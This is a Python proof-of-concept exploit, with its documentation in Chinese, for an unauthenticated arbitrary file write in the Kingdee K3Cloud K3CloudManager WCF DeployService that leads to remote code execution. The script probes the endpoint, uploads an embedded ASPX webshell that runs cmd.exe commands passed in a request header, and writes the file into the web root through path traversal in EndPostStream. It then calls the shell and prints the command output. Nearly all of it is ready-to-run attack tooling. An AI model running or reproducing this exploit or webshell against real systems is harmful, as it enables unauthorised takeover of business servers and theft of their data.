#!/usr/bin/env python3
r"""
Kingdee K3Cloud — K3CloudManager WCF DeployService Unauthenticated Arbitrary File Write -> RCE
=====================================================================================================
影响: K3Cloud 9.0.553.10 (产品线 "9.1"), 默认安装即存在利用面
前置: 目标 8098 入站放行 (Windows 防火墙默认拦截 8097/8098/8087/8088 入站; 放行后跨主机远程可达,
      不放行时仅本机回环可利用; 分布式部署/管理网场景必然放行; 2026-12-17 跨主机实测打通)
入口: http://<host>:8098/App/mservice  (K3CloudManager Windows 服务, BasicHttpBinding, Security.Mode=None)
认证: 无需任何凭据; 全程不经过 IIS 站点管线, 不受金蝶 WAF 影响

链路:
  1) BeginPostStream(stream)                     任意字节 -> Temp\ManagementService\PostStream\{GUID}
  2) EndPostStream(GUID, newName)                Path.Combine(KDExtPkg, newName) 无路径校验
                                                 newName = ..\..\..\WebSite\RptTimingFilePath\x.aspx
                                                 File.Move -> LocalSystem 身份写入站点目录
  3) GET /k3cloud/RptTimingFilePath/x.aspx       IIS 编译执行 -> 命令输出回显

用法:
  python poc_k3cloud_wcf_rce.py -u <target_uri> [-c <命令>] [-w <站点URI>]
  python poc_k3cloud_wcf_rce.py -u http://10.0.0.5:8098/App/mservice
  python poc_k3cloud_wcf_rce.py -u http://10.0.0.5:8098 -c "whoami & ipconfig"
  python poc_k3cloud_wcf_rce.py -u http://10.0.0.5/k3cloud -w http://10.0.0.5/k3cloud/
目标 URI 说明:
  支持 WCF 端点 URI (http://host:8098/App/mservice)、裸地址 (http://host:8098, 自动补 /App/mservice)
  或站点 URI (http://host/k3cloud, 此时 WCF 端点默认取同主机 8098 端口)。
  8098 = K3CloudManager WCF 服务的 http 端点 (出厂默认, 管理中心客户端代码硬编码 8087/8088/8097/8098)
  net.tcp 版 8088 托管同一契约; 8097/8087 为 IHostProxy。一般无需改端口。
"""
import argparse
import base64
import re
import secrets
import sys
import time
import urllib.error
import urllib.request
from urllib.parse import urlsplit, urlunsplit

ACT = "http://tempuri.org/IWebServerDeployer/"
# 站点根下未被 accessPolicy 限制 / 未被 handler 接管的目录, 按优先级尝试
EXEC_DIRS = ["RptTimingFilePath", "SFStempfilePath", "K3GuardHtmlReport", "PRINT", "Decorate", "goods", "resource", "KB"]

ASPX = '''<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
void Page_Load() {
    string cmd = Request.Headers["Cmd"];
    if (string.IsNullOrEmpty(cmd)) { Response.Write("K3-WCF-RCE"); return; }
    var psi = new ProcessStartInfo("cmd.exe", "/c " + cmd) { RedirectStandardOutput = true, RedirectStandardError = true, UseShellExecute = false, CreateNoWindow = true };
    var p = Process.Start(psi);
    string o = p.StandardOutput.ReadToEnd() + p.StandardError.ReadToEnd();
    p.WaitForExit();
    Response.Write("KD_WCF_RCE[" + o + "]");
}
</script>'''


class WCFRCE:
    def __init__(self, target_uri, web_uri=None, timeout=120):
        scheme, netloc, mgmt, web = self._parse_target(target_uri, web_uri)
        self.mgmt = mgmt
        self.web = web
        self.timeout = timeout
        self.shell_name = "k3" + secrets.token_hex(4) + ".aspx"
        self.shell_url = None

    @staticmethod
    def _parse_target(target_uri, web_uri=None):
        if "://" not in target_uri:
            target_uri = "http://" + target_uri
        p = urlsplit(target_uri)
        scheme = p.scheme or "http"
        host = p.hostname
        if not host:
            raise ValueError(f"无效的目标 URI: {target_uri}")
        try:
            port = p.port
        except ValueError:
            raise ValueError(f"无效的端口: {target_uri}")

        path = p.path or "/"
        host_for_url = f"[{host}]" if ":" in host else host

        # 判断目标 URI 类型: WCF 端点 / 裸地址 / 站点 URI
        stripped = path.strip("/")
        is_site_uri = stripped != "" and "mservice" not in path.lower()
        if is_site_uri:
            web = urlunsplit((scheme, p.netloc, path.rstrip("/") + "/", "", ""))
            mgmt = urlunsplit((scheme, f"{host_for_url}:8098", "/App/mservice", "", ""))
        else:
            if stripped == "":
                mgmt_netloc = p.netloc if port else f"{host_for_url}:8098"
                mgmt_path = "/App/mservice"
            else:
                mgmt_netloc = p.netloc
                mgmt_path = path
            mgmt = urlunsplit((scheme, mgmt_netloc, mgmt_path, "", ""))
            # 站点默认走 80 端口 (WCF 常见 8098 -> WEB 80)
            web_netloc = p.netloc if port == 80 else host_for_url
            web = f"{scheme}://{web_netloc}/k3cloud/"

        if web_uri:
            if "://" not in web_uri:
                web_uri = "http://" + web_uri
            web = web_uri if web_uri.endswith("/") else web_uri + "/"
        return scheme, p.netloc, mgmt, web

    def _soap(self, op, inner):
        env = (f'<?xml version="1.0" encoding="utf-8"?>'
               f'<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body>'
               f'<{op} xmlns="http://tempuri.org/">{inner}</{op}>'
               f'</s:Body></s:Envelope>')
        req = urllib.request.Request(self.mgmt, data=env.encode("utf-8"), method="POST", headers={
            "Content-Type": "text/xml; charset=utf-8",
            "SOAPAction": f'"{ACT}{op}"',
            "User-Agent": "Mozilla/5.0",
        })
        try:
            with urllib.request.urlopen(req, timeout=self.timeout) as r:
                return r.status, r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")

    @staticmethod
    def _result(tag, resp):
        m = re.search(rf"<{tag}Result>([^<]+)</{tag}Result>", resp)
        return m.group(1) if m else None

    def check(self):
        """未认证可达性探测: 调一个只读操作"""
        st, resp = self._soap("GetAPIVersion", "")
        ver = self._result("GetAPIVersion", resp)
        return st == 200 and ver is not None, ver, resp

    def upload(self, content: bytes):
        """Step 1: 任意字节落盘, 返回 GUID 句柄"""
        b64 = base64.b64encode(content).decode()
        st, resp = self._soap("BeginPostStream", f"<stream>{b64}</stream>")
        return self._result("BeginPostStream", resp), st, resp

    def write_to(self, guid, rel_path):
        """Step 2: 路径穿越写入. rel_path 相对于 KDExtPkg 目录, 或使用绝对路径"""
        st, resp = self._soap("EndPostStream",
                              f"<orgFileName>{guid}</orgFileName><newName>{rel_path}</newName>")
        return self._result("EndPostStream", resp), st, resp

    def fetch_shell(self, cmd):
        """Step 3: 触发执行并取回显"""
        req = urllib.request.Request(self.shell_url, headers={"User-Agent": "Mozilla/5.0", "Cmd": cmd})
        try:
            with urllib.request.urlopen(req, timeout=self.timeout) as r:
                return r.status, r.read().decode("gbk", "replace")
        except urllib.error.HTTPError as e:
            return e.code, ""

    def exploit(self, cmd="whoami"):
        ok, ver, raw = self.check()
        if not ok:
            return False, f"WCF 端点不可达或需认证: HTTP {self.check()[0]} {raw[:120]}"
        print(f"[*] WCF 端点未认证可达 (GetAPIVersion={ver})")

        for d in EXEC_DIRS:
            content = ASPX.encode("utf-8")
            guid, st, resp = self.upload(content)
            if not guid:
                return False, f"BeginPostStream 失败: HTTP {st} {resp[:120]}"
            # KDExtPkg -> ManagementService -> Temp -> K3Cloud ; 绝对路径同样可用 (Path.Combine 遇 rooted path 丢弃 base)
            rel = f"..\\..\\..\\WebSite\\{d}\\{self.shell_name}"
            written, st2, resp2 = self.write_to(guid, rel)
            if not written:
                print(f"[-] 写入 {d} 失败: HTTP {st2} {resp2[:100]}")
                continue
            print(f"[*] 穿越写入成功: {written}")
            self.shell_url = self.web + d + "/" + self.shell_name
            time.sleep(1)
            st3, body = self.fetch_shell(cmd)
            if "KD_WCF_RCE[" in body:
                out = body.split("KD_WCF_RCE[", 1)[1].rsplit("]", 1)[0]
                return True, out
            print(f"[-] {d} 写入成功但未执行 (HTTP {st3}), 换目录")
        return False, "所有候选目录均未执行"


def main():
    parser = argparse.ArgumentParser(
        description="Kingdee K3Cloud WCF DeployService 未授权任意文件写 RCE",
        add_help=True,
    )
    parser.add_argument("-u", "--url", required=True, metavar="URI", help="目标 URI, 如 http://host:8098/App/mservice")
    parser.add_argument("-c", "--cmd", default="whoami", metavar="CMD", help="要执行的命令 (默认 whoami)")
    parser.add_argument("-w", "--web-url", metavar="URI", help="站点 URI, 如 http://host/k3cloud/ (默认自动推导)")
    args = parser.parse_args()

    cmd = args.cmd
    try:
        x = WCFRCE(args.url, args.web_url)
    except ValueError as e:
        print(f"[-] {e}")
        sys.exit(1)
    print(f"[*] 目标: WCF={x.mgmt}  WEB={x.web}  命令={cmd!r}")
    ok, out = x.exploit(cmd)
    if ok:
        print(f"[+] RCE 成功 | webshell: {x.shell_url}\n[+] 命令输出:\n{out}")
    else:
        print(f"[-] 失败: {out}")
        sys.exit(1)


if __name__ == "__main__":
    main()
